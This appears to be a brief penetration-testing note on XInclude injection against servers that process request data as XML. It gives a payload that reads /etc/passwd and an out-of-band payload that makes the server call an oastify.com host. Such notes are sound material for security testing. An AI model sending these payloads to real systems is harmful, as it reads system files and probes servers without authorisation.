---
tags:
  - web
  - security
---
In cases where requests sent are not in XML format, but are processed by a XML processor, you can use [[XInclude]] to embed your own XML document to be processed.
```
<foo xmlns:xi="http://www.w3.org/2001/XInclude"> <xi:include parse="text" href="file:///etc/passwd"/></foo>
```
# Outbound Lookup
```
<tuu xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="http://s2vw48ru61rx1w2tt0sr91jjaag449sag23tri.oastify.com/foo"/></tuu>
```